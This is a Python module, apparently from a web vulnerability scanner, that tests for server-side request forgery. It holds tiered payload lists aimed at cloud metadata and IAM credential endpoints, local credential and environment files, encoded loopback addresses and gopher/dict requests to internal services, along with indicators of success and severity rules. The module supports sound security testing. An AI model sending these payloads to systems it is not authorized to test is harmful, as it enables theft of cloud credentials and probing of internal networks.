"""
SSRF Attack Module — Server-Side Request Forgery detection.
Tests for internal network access, cloud metadata, and URL manipulation.
"""
from .base_attack import BaseAttack, AttackResult
from ..models import Severity, FindingSource


class SSRFAttack(BaseAttack):
    name = "ssrf"
    display_name = "Server-Side Request Forgery (SSRF)"
    cwe_id = "CWE-918"
    owasp_category = "A10:2021 SSRF"
    finding_source = FindingSource.ATTACK_SSRF

    PAYLOADS = {
        "low": [
            "http://127.0.0.1",
            "http://localhost",
            "http://169.254.169.254/latest/meta-data/",
        ],
        "medium": [
            "http://127.0.0.1",
            "http://localhost",
            "http://169.254.169.254/latest/meta-data/",
            "http://[::1]",
            "http://0.0.0.0",
            "http://127.0.0.1:22",
            "http://127.0.0.1:3306",
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://169.254.169.254/metadata/v1/",
            "file:///etc/passwd",
            "http://127.1",
            "http://2130706433",  # 127.0.0.1 as decimal
        ],
        "high": [
            "http://127.0.0.1",
            "http://localhost",
            "http://169.254.169.254/latest/meta-data/",
            "http://[::1]",
            "http://0.0.0.0",
            "http://127.0.0.1:22",
            "http://127.0.0.1:3306",
            "http://127.0.0.1:6379",
            "http://127.0.0.1:27017",
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://169.254.169.254/metadata/v1/",
            "file:///etc/passwd",
            "file:///etc/shadow",
            "file:///proc/self/environ",
            "http://127.1",
            "http://2130706433",
            "http://017700000001",  # 127.0.0.1 as octal
            "http://0x7f000001",  # 127.0.0.1 as hex
            "gopher://127.0.0.1:25/_EHLO",
            "dict://127.0.0.1:6379/info",
            "http://localtest.me",  # Resolves to 127.0.0.1
            "http://spoofed.burpcollaborator.net",
        ],
    }

    # Indicators that SSRF was successful
    SSRF_INDICATORS = [
        # Cloud metadata
        "ami-id", "instance-id", "local-hostname", "public-hostname",
        "iam", "security-credentials", "instance-identity",
        # GCP metadata
        "computeMetadata", "google-cloud",
        # Azure metadata
        "azurefd",
        # File read
        "root:x:", "root:*:", "/bin/bash", "/bin/sh",
        # Internal services
        "SSH-", "MySQL", "redis_version", "MongoDB",
        # Network info
        "Connection refused", "Connection timed out",
        "No route to host",
    ]

    def get_payloads(self, mutation_level: str = "medium") -> list[str]:
        return self.PAYLOADS.get(mutation_level, self.PAYLOADS["medium"])

    def detect_vulnerability(self, result: AttackResult, payload: str) -> bool:
        if not result.response_body:
            return False

        body = result.response_body

        for indicator in self.SSRF_INDICATORS:
            if indicator in body:
                result.evidence = f"SSRF indicator in response: '{indicator}'"
                return True

        # Response code anomalies
        if result.response_code in (200, 301, 302) and "127.0.0.1" in payload:
            # Server responded successfully to localhost request
            if len(body) > 50 and "error" not in body.lower()[:200]:
                result.evidence = "Server responded to internal address request"
                return True

        # Cloud metadata response
        if "169.254.169.254" in payload and result.response_code == 200:
            result.evidence = "Cloud metadata endpoint accessible via SSRF"
            return True

        return False

    def _assess_severity(self, result: AttackResult) -> Severity:
        evidence = (result.evidence or "").lower()
        if "cloud metadata" in evidence or "iam" in evidence:
            return Severity.CRITICAL
        if "file read" in evidence or "root:x:" in evidence:
            return Severity.CRITICAL
        if "ssrf indicator" in evidence:
            return Severity.HIGH
        return Severity.HIGH  # SSRF is always at least HIGH
